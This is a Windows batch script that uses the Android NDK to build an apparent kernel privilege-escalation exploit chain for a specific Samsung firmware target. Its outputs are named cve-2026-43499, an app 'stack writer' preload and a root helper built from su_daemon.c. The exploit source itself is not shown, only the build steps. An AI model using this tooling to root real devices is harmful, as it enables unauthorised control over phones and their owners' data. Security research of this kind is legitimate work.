@echo off
rem Usage: build_f946b.bat [target-profile]   (default: f946b-F946BXXS7GZE5)
set TARGET=%~1
if "%TARGET%"=="" set TARGET=f946b-F946BXXS7GZE5
set NDK=C:\Users\admin\AppData\Local\Android\Sdk\ndk\30.0.15729638
set CC=%NDK%\toolchains\llvm\prebuilt\windows-x86_64\bin\aarch64-linux-android35-clang.cmd
set OUTDIR=build\%TARGET%
set TH=-DTARGET_HEADER=\"targets/%TARGET%/target.h\"
rem Native optimizations (O2 + thin LTO; pinning-test: codegen tuned for
rem the Cortex-X3 prime, runtime resolver picks prime/perf placement)
set OPT=-O2 -g0 -Wall -Wextra -march=armv8-a+crc+crypto -mtune=cortex-a715 -flto=thin -ffunction-sections -fdata-sections -fomit-frame-pointer -fno-unwind-tables -fno-asynchronous-unwind-tables -fvisibility=hidden -Wno-unused-parameter -Wno-sign-compare
set LDOPT=-flto=thin -Wl,--gc-sections -Wl,-O3
if not exist %OUTDIR% mkdir %OUTDIR%

echo === Building preload (root-umh) ===
call %CC% -fPIC %OPT% -Isrc %TH% src/main.c src/util.c src/slide.c src/fops.c src/pipe.c src/root.c src/preload.c src/futex_pi_v14.c -shared -pthread -Wl,--no-as-needed -llog -Wl,--as-needed %LDOPT% -o %OUTDIR%/cve-2026-43499
if errorlevel 1 (echo PRELOAD BUILD FAILED & exit /b 1)

echo === Building app preload (MCAST stack writer) ===
call %CC% -DAPP_PAYLOAD=1 -DSLIDE_STACK_WRITER=1 -fPIC %OPT% -Isrc %TH% src/main.c src/util.c src/slide_app.c src/fops.c src/pipe.c src/root.c src/preload.c src/futex_pi_v14.c -shared -pthread -Wl,--no-as-needed -llog -Wl,--as-needed %LDOPT% -o %OUTDIR%/cve-2026-43499-app.so
if errorlevel 1 (echo APP BUILD FAILED & exit /b 1)

echo === Building root helper ===
call %CC% -fPIE -pie %OPT% src/su_daemon.c -ldl %LDOPT% -o %OUTDIR%/cve-2026-43499-root
if errorlevel 1 (echo ROOT HELPER BUILD FAILED & exit /b 1)

echo === ALL BUILDS OK ===
